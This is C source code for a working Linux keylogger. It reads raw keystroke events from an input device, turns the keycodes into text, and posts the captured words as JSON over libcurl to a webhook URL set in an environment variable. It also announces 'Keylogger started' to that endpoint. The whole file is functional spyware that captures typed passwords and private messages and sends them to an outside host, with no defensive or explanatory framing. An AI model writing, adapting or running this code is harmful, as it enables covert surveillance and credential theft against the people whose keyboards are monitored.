#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <linux/input.h>
#include <curl/curl.h>
#include <cjson/cJSON.h>
#include <string.h>
#include <stdlib.h>

#define MAX_MESSAGE_LETTER_WEBHOOK 10
#define BUF_SIZE 64

const char *keymap[128] = {0};

void init_keymap () {
    keymap[KEY_A] = "a"; keymap[KEY_B] = "b"; keymap[KEY_C] = "c";
    keymap[KEY_D] = "d"; keymap[KEY_E] = "e"; keymap[KEY_F] = "f";
    keymap[KEY_G] = "g"; keymap[KEY_H] = "h"; keymap[KEY_I] = "i";
    keymap[KEY_J] = "j"; keymap[KEY_K] = "k"; keymap[KEY_L] = "l";
    keymap[KEY_M] = "m"; keymap[KEY_N] = "n"; keymap[KEY_O] = "o";
    keymap[KEY_P] = "p"; keymap[KEY_Q] = "q"; keymap[KEY_R] = "r";
    keymap[KEY_S] = "s"; keymap[KEY_T] = "t"; keymap[KEY_U] = "u";
    keymap[KEY_V] = "v"; keymap[KEY_W] = "w"; keymap[KEY_X] = "x";
    keymap[KEY_Y] = "y"; keymap[KEY_Z] = "z";
    keymap[KEY_0] = "0"; keymap[KEY_1] = "1"; keymap[KEY_2] = "2";
    keymap[KEY_3] = "3"; keymap[KEY_4] = "4"; keymap[KEY_5] = "5";
    keymap[KEY_6] = "6"; keymap[KEY_7] = "7"; keymap[KEY_8] = "8";
    keymap[KEY_9] = "9";
    keymap[KEY_SPACE] = " "; keymap[KEY_TAB] = "\t";
    keymap[KEY_ENTER] = "[enter]\n";
    keymap[KEY_BACKSPACE] = "[backspace]";
}

void webhook_logger(const char *msg) {
    const char *webhook_url = getenv("WEBHOOK_URL");
    if (!webhook_url) {
        fprintf(stderr, "WEBHOOK_URL environment variable not set\n");
        return;
    }

    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "content", msg);
    char *json_payload = cJSON_PrintUnformatted(root);

    CURL *curl = curl_easy_init();
    if (!curl) {
        fprintf(stderr, "Failed to initialize libcurl\n");
        cJSON_free(json_payload);
        cJSON_Delete(root);
        return;
    }

    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");

    curl_easy_setopt(curl, CURLOPT_URL, webhook_url);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_payload);

    CURLcode res = curl_easy_perform(curl);
    if (res != CURLE_OK)
        fprintf(stderr, "curl_easy_perform() failed: %s\n", curl_easy_strerror(res));

    curl_slist_free_all(headers);
    curl_easy_cleanup(curl);
    cJSON_free(json_payload);
    cJSON_Delete(root);
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <input_device>\n", argv[0]);
        return 1;
    }

    init_keymap(); // Initialize the keymap
    webhook_logger("Keylogger started"); // Send a message to the webhook indicating that the keylogger has started

    int fd = open(argv[1], O_RDONLY);
    if (fd < 0) {
        perror("Failed to open input device");
        return 1;
    }

    char buf[BUF_SIZE];
    int pos = 0;
    int msg_count = 0;
    struct input_event ev;

        while (read(fd, &ev, sizeof(ev)) == sizeof(ev)) {

        if (ev.type != EV_KEY || ev.value != 1) continue;

        if (ev.code == KEY_ENTER || ev.code == KEY_SPACE || ev.code == KEY_TAB) {
            if (pos > 0) {
                buf[pos] = '\0';
                webhook_logger(buf);
                msg_count++;
                pos = 0;
                if (msg_count >= MAX_MESSAGE_LETTER_WEBHOOK) {
                    msg_count = 0;
                }
            }
            continue;
        }

        if (ev.code == KEY_BACKSPACE) {
            if (pos > 0) pos--;
            continue;
        }

        if (ev.code < 128 && keymap[ev.code]) {
            const char *mapped = keymap[ev.code];
            size_t mlen = strlen(mapped);
            if (pos + mlen < BUF_SIZE) {
                memcpy(buf + pos, mapped, mlen);
                pos += mlen;
            }
            if (pos >= BUF_SIZE - 1) {
                buf[pos] = '\0';
                webhook_logger(buf);
                msg_count++;
                pos = 0;
                if (msg_count >= MAX_MESSAGE_LETTER_WEBHOOK) {
                    msg_count = 0;
                }
            }
        }
    }

    close(fd);
    return 0;
}
